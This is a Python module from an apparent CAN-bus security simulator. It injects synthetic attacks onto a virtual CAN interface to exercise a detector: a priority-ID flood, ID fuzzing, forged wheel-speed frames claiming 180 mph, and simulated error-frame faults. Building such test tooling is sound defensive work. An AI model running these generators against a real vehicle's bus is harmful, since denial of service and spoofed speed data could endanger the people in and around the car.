"""Inject synthetic attacks and simulated physical faults onto a CAN bus.

Modes:
  dos        Flood arbitration ID 0x000 (highest priority) every 1 ms for 3 s.
  fuzz       Random unknown arbitration IDs (0x500-0x7FF) with random DLC/payloads.
  spoof      Forged 0x200 WheelSpeeds frames claiming 180 mph, sent faster than the
             genuine ABS node so they interleave with (and outnumber) baseline traffic.
  bus_fault  Bursts of CAN error frames (stuff/form/bit/ACK errors, controller warnings)
             while the BCM's 0x400 heartbeat drops off the bus (via the replay control file).

Usage::

    python -m simulator.inject_attacks dos
    python -m simulator.inject_attacks spoof --duration 5
    python -m simulator.inject_attacks bus_fault --duration 4
"""

from __future__ import annotations

import argparse
import logging
import os
import random
import time
from collections.abc import Iterator
from pathlib import Path

import can
from cantools.database.can import Database

from simulator import DEFAULT_DBC_PATH, bus_unavailable_hint
from simulator.replay import DEFAULT_CONTROL_FILE, SuppressionControl, encode_frame, load_dbc

log = logging.getLogger("simulator.inject_attacks")

ScheduledFrame = tuple[float, can.Message]

# Linux SocketCAN error-class bits (include/uapi/linux/can/error.h).
CAN_ERR_CRTL = 0x00000004
CAN_ERR_PROT = 0x00000008
CAN_ERR_ACK = 0x00000020
CAN_ERR_BUSERROR = 0x00000080
CAN_ERR_CRTL_RX_WARNING = 0x04
CAN_ERR_CRTL_TX_WARNING = 0x08
CAN_ERR_PROT_BIT = 0x01
CAN_ERR_PROT_FORM = 0x02
CAN_ERR_PROT_STUFF = 0x04
CAN_ERR_DLC = 8

WHEEL_SPEEDS_ID = 0x200
BCM_STATUS_ID = 0x400
FUZZ_ID_RANGE = (0x500, 0x7FF)


def dos_frames(
    duration: float = 3.0, interval: float = 0.001, can_id: int = 0x000
) -> Iterator[ScheduledFrame]:
    """Flood a dominant (highest-priority) ID to starve legitimate traffic."""
    n = round(duration / interval)
    payload = bytes(8)
    for i in range(n):
        yield i * interval, can.Message(arbitration_id=can_id, is_extended_id=False, data=payload)


def fuzz_frames(
    duration: float = 3.0, interval: float = 0.002, rng: random.Random | None = None
) -> Iterator[ScheduledFrame]:
    """Random IDs outside the DBC with random DLC and payloads."""
    rng = rng or random.Random()
    lo, hi = FUZZ_ID_RANGE
    for i in range(round(duration / interval)):
        dlc = rng.randint(0, 8)
        yield (
            i * interval,
            can.Message(
                arbitration_id=rng.randint(lo, hi),
                is_extended_id=False,
                dlc=dlc,
                data=rng.randbytes(dlc),
            ),
        )


def spoof_frames(
    db: Database, duration: float = 3.0, interval: float = 0.005, speed_mph: float = 180.0
) -> Iterator[ScheduledFrame]:
    """Forged, well-formed 0x200 frames (correct DLC) with an abrupt jump to ``speed_mph``."""
    msg_def = db.get_message_by_frame_id(WHEEL_SPEEDS_ID)
    signals = {"FL": speed_mph, "FR": speed_mph, "RL": speed_mph, "RR": speed_mph}
    for i in range(round(duration / interval)):
        yield i * interval, encode_frame(msg_def, signals)


def error_frame(rng: random.Random) -> can.Message:
    """One SocketCAN error frame with a plausible physical-layer error class."""
    data = bytearray(CAN_ERR_DLC)
    kind = rng.choice(("stuff", "form", "bit", "ack", "crtl"))
    if kind == "ack":
        err_id = CAN_ERR_ACK | CAN_ERR_BUSERROR
    elif kind == "crtl":
        err_id = CAN_ERR_CRTL | CAN_ERR_BUSERROR
        data[1] = rng.choice((CAN_ERR_CRTL_RX_WARNING, CAN_ERR_CRTL_TX_WARNING))
    else:
        err_id = CAN_ERR_PROT | CAN_ERR_BUSERROR
        data[2] = {"stuff": CAN_ERR_PROT_STUFF, "form": CAN_ERR_PROT_FORM, "bit": CAN_ERR_PROT_BIT}[kind]
    data[6] = rng.randint(96, 127)  # tx error counter (error-passive region >= 128 is next)
    data[7] = rng.randint(96, 127)  # rx error counter
    return can.Message(
        arbitration_id=err_id, is_extended_id=False, is_error_frame=True, dlc=CAN_ERR_DLC, data=data
    )


def bus_fault_frames(
    duration: float = 4.0, burst_interval: float = 0.05, rng: random.Random | None = None
) -> Iterator[ScheduledFrame]:
    """Bursts of 1-5 error frames (1 ms apart) every ``burst_interval`` seconds."""
    rng = rng or random.Random()
    t = 0.0
    while t < duration:
        for j in range(rng.randint(1, 5)):
            yield t + j * 0.001, error_frame(rng)
        t += burst_interval * rng.uniform(0.5, 1.5)


def send_schedule(bus: can.BusABC, schedule: Iterator[ScheduledFrame]) -> int:
    """Send frames at their scheduled offsets (absolute schedule, no cumulative drift)."""
    t0 = time.perf_counter()
    sent = 0
    for offset, frame in schedule:
        delay = t0 + offset - time.perf_counter()
        if delay > 0:
            time.sleep(delay)
        frame.timestamp = time.time()
        try:
            bus.send(frame)
            sent += 1
        except can.CanError as exc:  # e.g. TX buffer full during a flood
            log.debug("send failed: %s", exc)
    return sent


def build_schedule(
    mode: str, *, db: Database, duration: float, rng: random.Random
) -> Iterator[ScheduledFrame]:
    if mode == "dos":
        return dos_frames(duration=duration)
    if mode == "fuzz":
        return fuzz_frames(duration=duration, rng=rng)
    if mode == "spoof":
        return spoof_frames(db, duration=duration)
    if mode == "bus_fault":
        return bus_fault_frames(duration=duration, rng=rng)
    raise ValueError(f"unknown mode {mode!r}")


DEFAULT_DURATIONS = {"dos": 3.0, "fuzz": 3.0, "spoof": 3.0, "bus_fault": 4.0}


def build_arg_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Inject synthetic CAN attacks / faults.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__.split("Usage::")[0].split("Modes:")[1] if __doc__ else None,
    )
    parser.add_argument("mode", choices=sorted(DEFAULT_DURATIONS))
    parser.add_argument("--duration", type=float, default=None, help="Seconds (mode default if omitted).")
    parser.add_argument("--interface", default=os.environ.get("CAN_INTERFACE", "socketcan"))
    parser.add_argument("--channel", default=os.environ.get("CAN_CHANNEL", "vcan0"))
    parser.add_argument("--dbc", type=Path, default=Path(os.environ.get("DBC_PATH", DEFAULT_DBC_PATH)))
    parser.add_argument("--seed", type=int, default=None)
    parser.add_argument("--control-file", type=Path, default=DEFAULT_CONTROL_FILE)
    return parser


def run_injection(
    mode: str,
    *,
    interface: str = "socketcan",
    channel: str = "vcan0",
    duration: float | None = None,
    dbc: Path = DEFAULT_DBC_PATH,
    seed: int | None = None,
    control_file: Path = DEFAULT_CONTROL_FILE,
) -> int:
    """Blocking: open the bus, inject ``mode`` for ``duration`` seconds, return frames sent.

    Used by the CLI and by the API's ``POST /api/simulate/{attack_type}`` (via a worker thread).
    """
    if mode not in DEFAULT_DURATIONS:
        raise ValueError(f"unknown mode {mode!r}")
    duration = duration if duration is not None else DEFAULT_DURATIONS[mode]
    schedule = build_schedule(mode, db=load_dbc(dbc), duration=duration, rng=random.Random(seed))
    with can.Bus(interface=interface, channel=channel) as bus:
        if mode == "bus_fault":
            SuppressionControl.write(control_file, [BCM_STATUS_ID], time.time() + duration)
            log.info("Suppressing 0x%03X heartbeats for %.1fs via %s", BCM_STATUS_ID, duration, control_file)
        log.info("Injecting %s on %s:%s for %.1fs", mode, interface, channel, duration)
        try:
            sent = send_schedule(bus, schedule)
        finally:
            if mode == "bus_fault":
                SuppressionControl.write(control_file, [], 0.0)
    log.info("Done, %d frames sent.", sent)
    return sent


def main(argv: list[str] | None = None) -> None:
    logging.basicConfig(
        level=os.environ.get("LOG_LEVEL", "INFO"), format="%(asctime)s %(levelname)s %(name)s: %(message)s"
    )
    args = build_arg_parser().parse_args(argv)
    try:
        run_injection(
            args.mode,
            interface=args.interface,
            channel=args.channel,
            duration=args.duration,
            dbc=args.dbc,
            seed=args.seed,
            control_file=args.control_file,
        )
    except (OSError, can.CanError) as exc:
        log.error(bus_unavailable_hint(args.interface, args.channel, exc))
        raise SystemExit(1) from None


if __name__ == "__main__":
    main()
